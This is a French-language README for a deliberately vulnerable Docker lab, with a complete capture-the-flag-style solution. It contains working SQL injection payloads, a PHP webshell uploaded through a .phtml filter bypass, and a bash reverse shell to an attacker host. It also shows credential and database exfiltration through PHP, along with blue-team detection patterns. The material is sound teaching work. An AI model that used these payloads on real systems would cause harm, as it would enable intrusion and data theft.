# Lab CyberRange — "Operation WebShell"

> Lab pédagogique de cybersécurité offensive  
> Niveau : Débutant+ | Durée : 2-3h | Stack : Docker

---

## Architecture

```
Réseau Docker : cyberlab_net (172.28.0.0/24)

┌─────────────────────┐        ┌──────────────────────────┐
│  ATTAQUANT          │        │  CIBLE (webserver)       │
│  kali-rolling       │──────▶ │  172.28.0.10             │
│  172.28.0.99        │        │                          │
│                     │        │  Apache 2.4 + PHP 7.4    │
│  nmap, curl,        │        │  App web vulnérable      │
│  sqlmap, netcat     │        │  /uploads/ exécutable    │
└─────────────────────┘        └────────────┬─────────────┘
                                            │
                               ┌────────────▼─────────────┐
                               │  BASE DE DONNÉES         │
                               │  172.28.0.11             │
                               │                          │
                               │  MySQL 5.7               │
                               │  Données sensibles       │
                               └──────────────────────────┘

Ports exposés sur l'hôte :
  8080 → webserver:80   (app vulnérable)
  3306 → db:3306        (MySQL)
```

| Conteneur         | IP           | Port hôte | Rôle                        |
|-------------------|--------------|-----------|-----------------------------|
| cyberlab-web      | 172.28.0.10  | 8080      | Serveur web vulnérable      |
| cyberlab-db       | 172.28.0.11  | 3306      | Base MySQL avec données     |
| cyberlab-attacker | 172.28.0.99  | —         | Machine attaquante (Kali)   |

---

## Déploiement

```bash
# Lancer le lab
docker compose up -d --build

# Accéder à la cible (navigateur)
# http://localhost:8080

# Accéder au conteneur attaquant
docker exec -it cyberlab-attacker bash

# Arrêter le lab
docker compose down -v
```

> **Note :** MySQL met ~15 secondes à s'initialiser. Si le login retourne
> "Erreur de connexion", attendre quelques secondes et réessayer.

---

## Vulnérabilités implémentées

| # | Page | Vulnérabilité | OWASP |
|---|------|---------------|-------|
| 1 | `login.php` | Injection SQL (concaténation directe) | A03:Injection |
| 2 | `upload.php` | Blacklist d'extensions incomplète (`.phtml` non filtré) | A05:Misconfiguration |
| 3 | `/uploads/` | PHP activé dans le répertoire d'upload | A05:Misconfiguration |
| 4 | `login.php` | Requête SQL exposée en commentaire HTML (DEBUG) | A05:Misconfiguration |
| 5 | Env vars | Credentials DB en variables d'environnement lisibles | A02:Cryptographic Failures |
| 6 | BDD | Mots de passe stockés en clair, données sensibles sans chiffrement | A02:Cryptographic Failures |

---

## Scénario d'attaque (indices)

### Objectif
Obtenir une exécution de commandes sur le serveur, puis exfiltrer les credentials sensibles stockés en base de données.

### Phase 1 — Reconnaissance
- Scanner le port 80 avec `nmap -sV`
- Inspecter les headers HTTP (`curl -I`)
- Explorer manuellement l'application
- **Afficher le code source** de chaque page (indices cachés ?)

### Phase 2 — Injection SQL
- Le formulaire de login est-il protégé contre les injections ?
- Tester avec un `'` simple dans le champ username
- Inspecter la réponse HTML (commentaire DEBUG ?)
- Objectif : se connecter en tant qu'admin sans connaître le mot de passe

### Phase 3 — Upload de webshell
- La page `/upload.php` valide-t-elle vraiment le type de fichier ?
- Créer un fichier PHP minimaliste : `<?php system($_GET["cmd"]); ?>`
- L'upload direct `.php` est bloqué — quelle extension Apache exécute aussi comme PHP ?
- Vérifier l'exécution avec `?cmd=id`

### Phase 4 — Reverse shell
- Ouvrir un listener `nc -lvnp 4444` sur la machine attaquante
- Déclencher un reverse shell via le webshell
- Commande Bash : `bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`

### Phase 5 — Post-exploitation
- Lister les variables d'environnement du processus (`env`)
- Se connecter à MySQL via PHP ou mysql CLI
- Exfiltrer les tables `users` et `documents`

---

## Writeup complet

<details>
<summary>⚠️ Solution détaillée — ne pas ouvrir avant d'avoir essayé</summary>

### Phase 1 — Reconnaissance

```bash
# Depuis le conteneur attaquant
nmap -sV -p 80 172.28.0.10
# → Apache/2.4.54 (Debian)

curl -I http://172.28.0.10
# → X-Powered-By: PHP/7.4.33

# Code source de index.php
curl -s http://172.28.0.10 | grep "<!--"
# → <!-- TODO: supprimer les comptes de test avant mise en prod -->
```

### Phase 2 — Injection SQL

```bash
curl -s -X POST http://172.28.0.10/login.php \
  --data-urlencode "username=' OR '1'='1' #" \
  --data-urlencode "password=x" | grep -E "DEBUG|alert-"
```

Requête SQL construite :
```sql
SELECT * FROM users WHERE username = '' OR '1'='1' #' AND password = 'x'
-- Le # commente la condition password → premier user retourné = admin
```

**Résultat :** connexion réussie en tant qu'`admin (rôle: admin)`

#### Automatiser avec sqlmap
```bash
sqlmap -u "http://172.28.0.10/login.php" \
       --data="username=admin&password=test" \
       --dbms=mysql --dump --batch
```

### Phase 3 — Upload de webshell

```bash
# Créer le webshell
echo '<?php system($_GET["cmd"]); ?>' > /tmp/shell.php

# .php est bloqué → essayer .phtml (absent de la blacklist)
cp /tmp/shell.php /tmp/shell.phtml

curl -s -X POST http://172.28.0.10/upload.php \
  -F "document=@/tmp/shell.phtml" | grep "alert-"
# → alert-success : fichier déposé

# Tester l'exécution
curl "http://172.28.0.10/uploads/shell.phtml?cmd=id"
# → uid=33(www-data) gid=33(www-data)
```

**Pourquoi `.phtml` fonctionne :**  
La blacklist PHP vérifie `['php','php3','php4','exe','sh','bat','cmd']` — `.phtml` n'y est pas.  
Apache est configuré pour exécuter `.phtml` comme du PHP via `SetHandler application/x-httpd-php`.

### Phase 4 — Reverse shell

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — déclenchement
curl -G "http://172.28.0.10/uploads/shell.phtml" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/172.28.0.99/4444 0>&1'"
```

Shell obtenu : `www-data@webserver:/var/www/html/uploads$`

### Phase 5 — Post-exploitation

```bash
# Variables d'environnement → credentials DB
env | grep DB_
# DB_HOST=172.28.0.11
# DB_USER=webapp
# DB_PASS=webapp123
# DB_NAME=labdb

# Exfiltration via PHP (mysql CLI absent sur le serveur web)
php -r "
\$c = new mysqli('172.28.0.11','webapp','webapp123','labdb');
\$r = \$c->query('SELECT * FROM documents');
while(\$row = \$r->fetch_assoc()){ echo implode(' | ',\$row).PHP_EOL; }
"
```

**Données exfiltrées :**
```
Accès SSH  → srv-prod-01 : root / Str0ngP@ss2024
             srv-backup  : backup / backup123
Accès VPN  → vpnuser / VpnC0rp!2024
```

#### Aller plus loin — compte root MySQL
```bash
php -r "
\$c = new mysqli('172.28.0.11','root','r00tpassword','');
\$r = \$c->query(\"SELECT LOAD_FILE('/etc/passwd')\");
\$row = \$r->fetch_row();
echo \$row[0];
"
```

</details>

---

## Compétences développées

| Domaine | Compétences |
|---------|-------------|
| Réseau | Scan Nmap, fingerprinting de service, lecture de headers HTTP |
| Web | Injection SQL manuelle, contournement de filtre d'upload, webshell PHP |
| Linux | Variables d'environnement, reverse shell Bash, living off the land |
| Bases de données | Requêtes MySQL, exfiltration de données via PHP |
| Outils | nmap, curl, netcat, sqlmap, mysql CLI |
| Concepts | OWASP Top 10, kill chain offensive, blacklist vs whitelist |

---

## Bonus — Blue Team / Détection

### Surveiller les logs Apache en temps réel

```bash
# Depuis l'hôte
docker exec cyberlab-web tail -f /var/log/apache2/access.log
```

### Patterns d'attaque à détecter

```bash
# Injection SQL dans les logs
docker exec cyberlab-web grep -iE "OR.*1.*=.*1|UNION|SELECT" /var/log/apache2/access.log

# Upload de fichiers suspects
docker exec cyberlab-web grep -E "POST.*upload" /var/log/apache2/access.log

# Exécution de webshell
docker exec cyberlab-web grep -E "\.phtml|\.php5|cmd=|system\(" /var/log/apache2/access.log
```

### Ajouter Splunk (optionnel)

Ajouter dans `docker-compose.yml` :
```yaml
splunk:
  image: splunk/splunk:latest
  environment:
    SPLUNK_START_ARGS: --accept-license
    SPLUNK_PASSWORD: "Splunk123!"
  ports:
    - "8000:8000"
  volumes:
    - splunk-data:/opt/splunk/var
```

Accès : http://localhost:8000 — `admin / Splunk123!`

Requêtes SPL utiles :
```spl
# Détecter les injections SQL
index=main | search uri_query="*OR*1*=*1*" OR uri_query="*UNION*"

# Détecter l'exécution de webshell
index=main | search uri_path="*/uploads/*.phtml*" OR uri_path="*/uploads/*.php*"

# Timeline d'une attaque
index=main | timechart count by uri_path
```

---

## Structure des fichiers

```
cyberlab/
├── docker-compose.yml
├── README.md
├── db/
│   └── init.sql              ← Schéma + données sensibles
└── webserver/
    ├── Dockerfile
    ├── conf/
    │   └── apache.conf       ← PHP activé dans /uploads (vulnérable)
    └── app/
        ├── index.php         ← Page d'accueil (indice en commentaire HTML)
        ├── login.php         ← Formulaire SQLi + debug query visible
        ├── upload.php        ← Upload avec blacklist incomplète
        └── uploads/          ← Répertoire d'upload exécutable
```

---

> ⚠️ **Usage strictement pédagogique.**  
> Ce lab est conçu pour un environnement isolé. Ne jamais reproduire ces
> techniques sur des systèmes sans autorisation explicite écrite.
